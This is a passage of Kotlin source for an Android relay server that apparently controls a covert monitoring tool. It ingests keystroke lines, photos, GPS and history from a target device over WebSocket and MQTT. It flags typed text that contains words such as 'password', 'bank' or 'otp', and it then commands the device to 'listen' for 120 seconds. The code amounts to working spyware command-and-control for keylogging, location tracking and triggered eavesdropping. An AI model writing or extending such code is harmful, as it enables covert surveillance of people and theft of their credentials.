    fun broadcast(plain: String) {
        synchronized(lock) { viewers.toList() }.forEach { it.sendText(plain) }
    }

    fun broadcastBinary(b: ByteArray) {
        synchronized(lock) { viewers.toList() }.forEach { it.sendBinary(b) }
    }

    fun ingestDevice(plain: String) {
        val o = try { JSONObject(plain) } catch (e: Exception) { return }
        val t = o.optString("type")
        val id = o.optString("id")
        if (id.isNotEmpty() && !firstSeen(id)) {
            sendToDevice(JSONObject().put("type", "ack").put("id", id).toString())
            return
        }
        var dirty = false
        var rejected = ""
        var suppressBroadcast = false
        var seenDirty = id.isNotEmpty()
        var outPlain = plain
        val keyAlerts = mutableListOf<JSONObject>()
        if (t == "settings") {
            val v = o.optJSONObject("values")
            synchronized(lock) {
                val s = settings ?: JSONObject().also { settings = it }
                if (v != null) {
                    val ks = v.keys()
                    while (ks.hasNext()) { val k = ks.next(); s.put(k, v.get(k)) }
                }
                val ks = o.keys()
                while (ks.hasNext()) { val k = ks.next()
                    if (k != "type" && k != "values" && k != "proto" && k != "dev" && k != "id") s.put(k, o.get(k))
                }
            }
            saveSettings()
        }
        if (t == "photo") {
            val b64 = o.optString("b64")
            val jpeg = try { java.util.Base64.getDecoder().decode(b64) } catch (e: Exception) { null }
            if (jpeg != null && SavePolicy.isJpeg(jpeg)) { photo = b64; dirty = true }
            else rejected = "invalid or empty JPEG"
        }
        if (t == "gps" || t == "loc") { gps = o; dirty = true }
        if (t == "keys") {
            val lines = o.optJSONArray("lines")
            if (lines != null) {
                val raw = (0 until minOf(lines.length(), 50)).map { lines.optString(it) }
                val ids = o.optJSONArray("lineIds") ?: o.optJSONArray("ids")
                val filtered = keyLines(raw, ids, o.optJSONArray("ats") ?: o.optJSONArray("times"), o.optJSONArray("sessions"))
                val vals = filtered.lines
                if (filtered.touched) seenDirty = true
                if (vals.isEmpty() && raw.any { it.isNotEmpty() }) {
                    suppressBroadcast = true
                } else if (vals.isNotEmpty()) {
                    outPlain = JSONObject(o.toString())
                        .put("lines", JSONArray().also { a -> vals.forEach { a.put(it) } })
                        .put("lineIds", JSONArray().also { a -> filtered.ids.forEach { a.put(it) } })
                        .put("ats", JSONArray().also { a -> filtered.ats.forEach { a.put(it) } })
                        .put("sessions", JSONArray().also { a -> filtered.sessions.forEach { a.put(it) } }).toString()
                    synchronized(lock) {
                        for (i in vals.indices) {
                            keysList.addFirst(vals[i]); keyIdsList.addFirst(filtered.ids[i])
                            keyAtsList.addFirst(filtered.ats[i]); keySessionsList.addFirst(filtered.sessions[i])
                        }
                        while (keysList.size > 2000) keysList.removeLast()
                        while (keyIdsList.size > 2000) keyIdsList.removeLast()
                        while (keyAtsList.size > 2000) keyAtsList.removeLast()
                        while (keySessionsList.size > 2000) keySessionsList.removeLast()
                        val kws = settings?.optJSONArray("keywords")?.takeIf { it.length() > 0 } ?: org.json.JSONArray(listOf("password", "bank", "code", "otp"))
                        for (l in vals) for (i in 0 until kws.length()) {
                            val k = kws.optString(i)
                            if (k.isNotEmpty() && l.contains(k, ignoreCase = true)) {
                                val a = JSONObject().put("type", "alert").put("dev", o.optString("dev"))
                                    .put("title", "Keyword: " + k).put("reason", l)
                                    .put("feature", "keywordTriggers").put("ok", true).put("at", System.currentTimeMillis() / 1000)
                                alerts.addFirst(a); while (alerts.size > 200) alerts.removeLast()
                                keyAlerts.add(a)
                            }
                        }
                        dirty = true
                    }
                }
            }
        }
        if (t == "hist") {
            val rows = o.optJSONArray("rows")
            if (rows != null) synchronized(lock) {
                val seen = HashSet<String>()
                meta.hist.forEach { seen.add(histKey(it)) }
                val outerDev = o.optString("dev")
                for (i in 0 until minOf(rows.length(), 500)) {
                    val r = rows.optJSONObject(i) ?: continue
                    val copy = JSONObject(r.toString())
                    copy.remove("b64")
                    if (copy.optString("dev").isEmpty() && outerDev.isNotEmpty()) copy.put("dev", outerDev)
                    val k = histKey(copy)
                    if (seen.add(k)) meta.hist.addLast(copy)
                }
                while (meta.hist.size > 500) meta.hist.removeFirst()
                dirty = true
            }
        }
        if (t == "alert") {
            synchronized(lock) {
                alerts.addFirst(o); while (alerts.size > 200) alerts.removeLast()
                val f = o.optString("feature")
                if (f.isNotEmpty()) healthMap.put(f, if (o.optBoolean("ok")) "" else o.optString("reason"))
            }
            dirty = true
        }
        if (dirty) scheduleMetaSave()
        if (seenDirty) saveSeenIds()
        if (rejected.isNotEmpty()) {
            val err = JSONObject().put("type", "media-error").put("media", "photo")
                .put("reason", rejected).put("at", System.currentTimeMillis()).toString()
            broadcast(err)
            pushText(err)
        } else if (!suppressBroadcast) {
            broadcast(outPlain)
            if (o.optBoolean("push", true)) pushText(outPlain)
            for (a in keyAlerts) {
                broadcast(a.toString())
                pushText(a.toString())
                sendToDevice(JSONObject().put("type", "cmd").put("cmd", "listen").put("seconds", 120).toString())
            }
        }
        if (id.isNotEmpty()) {
            sendToDevice(JSONObject().put("type", "ack").put("id", id).toString())
        }
    }

    private fun histKey(o: JSONObject): String {
        val t = o.opt("t")?.toString() ?: "0"
        val at = o.opt("at")?.toString() ?: ""
        return listOf(t, at, o.optString("type"), o.optString("title"), o.optString("reason")).joinToString("|")
    }

    fun noteWebViewAttached() {
        webViewEverAttached = true
        drainHandler.removeCallbacks(drainRunnable)
        scheduleDrainCheck()
    }

    private fun scheduleDrainCheck() {
        drainHandler.removeCallbacks(drainRunnable)
        val hasPending = synchronized(pendingPushLock) { pendingPush.isNotEmpty() || pendingBin.isNotEmpty() }
        if (hasPending && RelayService.webView != null) drainHandler.postDelayed(drainRunnable, 2000)
    }

    private fun postBin(w: android.webkit.WebView, d: ByteArray) {
        if (d.isEmpty()) return
        if (d[0] == 0x01.toByte()) {
            val b64 = android.util.Base64.encodeToString(d.copyOfRange(1, d.size), android.util.Base64.NO_WRAP)
            w.post { w.evaluateJavascript("__frame('" + b64 + "')", null) }
            return
        }
        val b64 = android.util.Base64.encodeToString(d, android.util.Base64.NO_WRAP)
        w.post { w.evaluateJavascript("__bin('" + b64 + "')", null) }
    }

    fun pushSnapshot() {
        pushText(snapshot())
        drainPending()
        scheduleDrainCheck()
    }

    private fun drainPending() {
        val w = RelayService.webView ?: return
        val drained: List<String>
        val drainedBin: List<ByteArray>
        synchronized(pendingPushLock) {
            drained = pendingPush.toList()
            pendingPush.clear()
            drainedBin = pendingBin.toList()
            pendingBin.clear()
        }
        for (j in drained) w.post { w.evaluateJavascript("ws.onmessage({data:" + JSONObject.quote(j) + "})", null) }
        for (b in drainedBin) postBin(w, b)
    }

    fun pushText(json: String) {
        val w = RelayService.webView
        if (w == null) {
            synchronized(pendingPushLock) {
                pendingPush.addLast(json)
                while (pendingPush.size > 200) pendingPush.removeFirst()
            }
            return
        }
        w.post { w.evaluateJavascript("ws.onmessage({data:" + JSONObject.quote(json) + "})", null) }
    }

    fun pushBin(d: ByteArray) {
        if (d.isEmpty()) return
        val w = RelayService.webView
        if (w == null) {
            synchronized(pendingPushLock) {
                pendingBin.addLast(d)
                PendingBinCore.evict(pendingBin, 200)
            }
            return
        }
        postBin(w, d)
    }

    private fun constEq(a: String?, b: String): Boolean {
        if (a == null || a.length != b.length) return false
        var r = 0
        for (i in a.indices) r = r or (a[i].code xor b[i].code)
        return r == 0
    }

    override fun openWebSocket(handshake: NanoHTTPD.IHTTPSession): WebSocket {
        if (!localOrTailnet(handshake.remoteIpAddress)) return Client(handshake, false, false, false)
        if (handshake.uri == "/mqtt") {
            if (!tailnetOrLoopback(handshake.remoteIpAddress)) return Client(handshake, false, false, false)
            val mqttTok = handshake.parameters["token"]?.firstOrNull() ?: handshake.parameters["t"]?.firstOrNull() ?: bearer(handshake)
            val mqttAuthed = mqttTok != null && (constEq(mqttTok, BuildConfig.TOKEN) || constEq(mqttTok, BuildConfig.VIEWER) || constEq(mqttTok, BuildConfig.CONTROL))
            val okMqtt = mqttTok == null || mqttAuthed
            return MqttClient(handshake, okMqtt, mqttAuthed)
        }
        val tok = handshake.parameters["token"]?.firstOrNull() ?: handshake.parameters["t"]?.firstOrNull() ?: bearer(handshake)
        if (tok == null) return Client(handshake, false, false, false)
        val isDevice = constEq(tok, BuildConfig.TOKEN)
        return Client(handshake, isDevice, isDevice || constEq(tok, BuildConfig.VIEWER) || constEq(tok, BuildConfig.CONTROL), isDevice || constEq(tok, BuildConfig.CONTROL))
    }

    inner class MqttClient(hs: NanoHTTPD.IHTTPSession, private val okTok: Boolean, private val authed: Boolean) : WebSocket(hs) {
        private val topics = java.util.concurrent.CopyOnWriteArraySet<String>()
        private var rx = ByteArray(0)
        private var unauthedCounted = false

        fun subscribed(topic: String): Boolean = topics.contains(topic)
        fun sendMqttBytes(b: ByteArray) {
            try { sendFrame(WebSocketFrame(WebSocketFrame.OpCode.Binary, true, b)) } catch (e: IOException) {}
        }

        override fun onOpen() {
            if (!okTok) { close(WebSocketFrame.CloseCode.PolicyViolation, "bad token", false); return }
            if (mqttClients.size >= 8) { close(WebSocketFrame.CloseCode.PolicyViolation, "too many mqtt clients", false); return }
            mqttClients.add(this)
            if (!authed) { unauthedCounted = true; mqttUnauthed.incrementAndGet() }
        }
        @Synchronized private fun release() {
            mqttClients.remove(this)
            if (unauthedCounted) { unauthedCounted = false; mqttUnauthed.decrementAndGet() }
        }
        override fun onClose(code: WebSocketFrame.CloseCode?, reason: String?, remote: Boolean) { release() }
        override fun onException(e: IOException) { release() }
        override fun onPong(p: WebSocketFrame) {}

        override fun onMessage(frame: WebSocketFrame) {
            if (frame.opCode != WebSocketFrame.OpCode.Binary) return
            if (frame.binaryPayload.isEmpty()) return
            rx = rx + frame.binaryPayload
            while (true) {
                if (rx.size < 2) return
                var mult = 1
                var len = 0
                var i = 1
                var done = false
                while (i < rx.size && i <= 4) {
                    val b = rx[i].toInt() and 0xff
                    i++
                    len += (b and 0x7f) * mult
                    if ((b and 0x80) == 0) { done = true; break }
                    mult *= 128
                }
                if (!done) { if (i > 4) rx = ByteArray(0); return }
                val total = i + len
                if (total > 16 * 1024 * 1024) { rx = ByteArray(0); return }
                if (rx.size < total) return
                val packet = rx.copyOfRange(0, total)
                rx = if (rx.size == total) ByteArray(0) else rx.copyOfRange(total, rx.size)
                handlePacket(packet, i)
            }
        }

        private fun handlePacket(packet: ByteArray, headerLen: Int) {
            if (packet.size < headerLen) return
            val type = (packet[0].toInt() and 0xff) ushr 4
            val flags = packet[0].toInt() and 0x0f
            val body = packet.copyOfRange(headerLen, packet.size)
            when (type) {
                1 -> sendMqttBytes(byteArrayOf(0x20, 0x02, 0x00, 0x00))
                12 -> sendMqttBytes(byteArrayOf(0xD0.toByte(), 0x00))
                8 -> {
                    if (body.size < 2) return
                    val pid = body.copyOfRange(0, 2)
                    var pos = 2
                    val codes = java.io.ByteArrayOutputStream()
                    var wantsDown = false
                    while (pos + 2 <= body.size) {
                        val tlen = ((body[pos].toInt() and 0xff) shl 8) or (body[pos + 1].toInt() and 0xff)
                        pos += 2
                        if (pos + tlen + 1 > body.size) break
                        val topic = String(body, pos, tlen, Charsets.UTF_8)
                        pos += tlen
                        val qos = body[pos].toInt() and 0x03
                        pos += 1
                        topics.add(topic)
                        codes.write(if (qos > 0) 1 else 0)
                        if (topic == mqttTopic("down")) wantsDown = true
                    }
                    sendMqttBytes(mqttFrame(9, 0, pid + codes.toByteArray()))
                    if (wantsDown) drainPendingMqttDown(this)
                }
                10 -> {
                    if (body.size < 2) return
                    val pid = body.copyOfRange(0, 2)
                    var pos = 2
                    while (pos + 2 <= body.size) {
                        val tlen = ((body[pos].toInt() and 0xff) shl 8) or (body[pos + 1].toInt() and 0xff)
                        pos += 2
                        if (pos + tlen > body.size) break
                        val topic = String(body, pos, tlen, Charsets.UTF_8)
                        pos += tlen
                        topics.remove(topic)
                    }
                    sendMqttBytes(mqttFrame(11, 0, pid))
                }
                3 -> {
                    if (body.size < 2) return
                    val qos = (flags ushr 1) and 0x03
                    val tlen = ((body[0].toInt() and 0xff) shl 8) or (body[1].toInt() and 0xff)
                    var pos = 2
                    if (pos + tlen > body.size) return
                    val topic = String(body, pos, tlen, Charsets.UTF_8)
                    pos += tlen
                    if (qos > 0) {
                        if (pos + 2 > body.size) return
                        val pid = body.copyOfRange(pos, pos + 2)
                        pos += 2
                        if (qos == 1) sendMqttBytes(byteArrayOf(0x40, 0x02, pid[0], pid[1]))
                    }
                    val payload = body.copyOfRange(pos, body.size)
                    val base = Crypto.topic()
                    if (topic == "$base/up") {
                        val plain = String(payload, Charsets.UTF_8)
                        Crypto.open(plain)?.let { ingestDevice(it) }
                    } else if (topic == "$base/bin") {
                        Crypto.openBinary(payload)?.let {
                            pushBin(it)
                            broadcastBinary(it)
                        }
                    }
                }
            }
        }
    }

    inner class Client(
        hs: NanoHTTPD.IHTTPSession,
        private val isDevice: Boolean,
        private val okTok: Boolean,
        private val canControl: Boolean
    ) : WebSocket(hs) {

        fun sendText(s: String): Boolean {
            return try { sendFrame(WebSocketFrame(WebSocketFrame.OpCode.Text, true, s.toByteArray())); true } catch (e: IOException) { false }
        }
        fun sendBinary(b: ByteArray) {
            try { sendFrame(WebSocketFrame(WebSocketFrame.OpCode.Binary, true, b)) } catch (e: IOException) { }
        }

        override fun onOpen() {
            if (!okTok) { close(WebSocketFrame.CloseCode.PolicyViolation, "bad token", false); return }
            alive[this] = true
            if (isDevice) {
                synchronized(lock) {
                    device?.let { runCatching { it.close(WebSocketFrame.CloseCode.GoingAway, "superseded", false) } }
                    device = this
                }
                val s = settings ?: JSONObject()
                val bools = JSONObject()
                val msg = JSONObject().put("type", "settings")
                val keys = s.keys()
                while (keys.hasNext()) { val k = keys.next(); val v = s.get(k)
                    if (v is Boolean) bools.put(k, v) else msg.put(k, v) }
                msg.put("values", bools)
                msg.put("sync", true)
                sendToDevice(msg.toString())
            } else {
                if (synchronized(lock) { viewers.size } >= 32) {
                    close(WebSocketFrame.CloseCode.PolicyViolation, "too many viewers", false)
                    return
                }
                synchronized(lock) { viewers.add(this) }
                sendText(snapshot())
                sendText(JSONObject().put("type", "relayStatus").put("state", "up").toString())
            }
        }

        override fun onClose(code: WebSocketFrame.CloseCode?, reason: String?, remote: Boolean) {
            alive.remove(this)
            synchronized(lock) { if (device === this) device = null; viewers.remove(this) }
        }

        override fun onMessage(frame: WebSocketFrame) {
            val op = frame.opCode
            if (isDevice) {
                if (synchronized(lock) { device } !== this) return
                if (op == WebSocketFrame.OpCode.Binary) {
                    Crypto.openBinary(frame.binaryPayload)?.let { pushBin(it); broadcastBinary(it) }
                    return
                }
                if (op != WebSocketFrame.OpCode.Text) return
                RelayCrypto.open(String(frame.binaryPayload))?.let { upSeen.set(System.currentTimeMillis()); ingestDevice(it) }
            } else {
                if (op != WebSocketFrame.OpCode.Text) return
                if (!canControl) return
                val t = String(frame.binaryPayload)
                runCatching { JSONObject(t) }.getOrNull()?.let { m ->
                    if (m.optString("type") == "settings") {
                        synchronized(lock) {
                            val s = settings ?: JSONObject().also { settings = it }
                            m.optJSONObject("values")?.let { v -> v.keys().forEach { k -> s.put(k, v.get(k)) } }
                            m.keys().forEach { k -> if (k != "type" && k != "values" && k != "proto" && k != "dev" && k != "id") s.put(k, m.get(k)) }
                        }
                        saveSettings()
                    }
                }
                if (!sendToDevice(t)) sendText("{\"type\":\"status\",\"online\":false,\"note\":\"no device connected\"}")
                broadcast(t)
            }
        }

        override fun onPong(p: WebSocketFrame) { alive[this] = true }
        override fun onException(e: IOException) { alive.remove(this); synchronized(lock) { if (device === this) device = null; viewers.remove(this) } }
    }
}
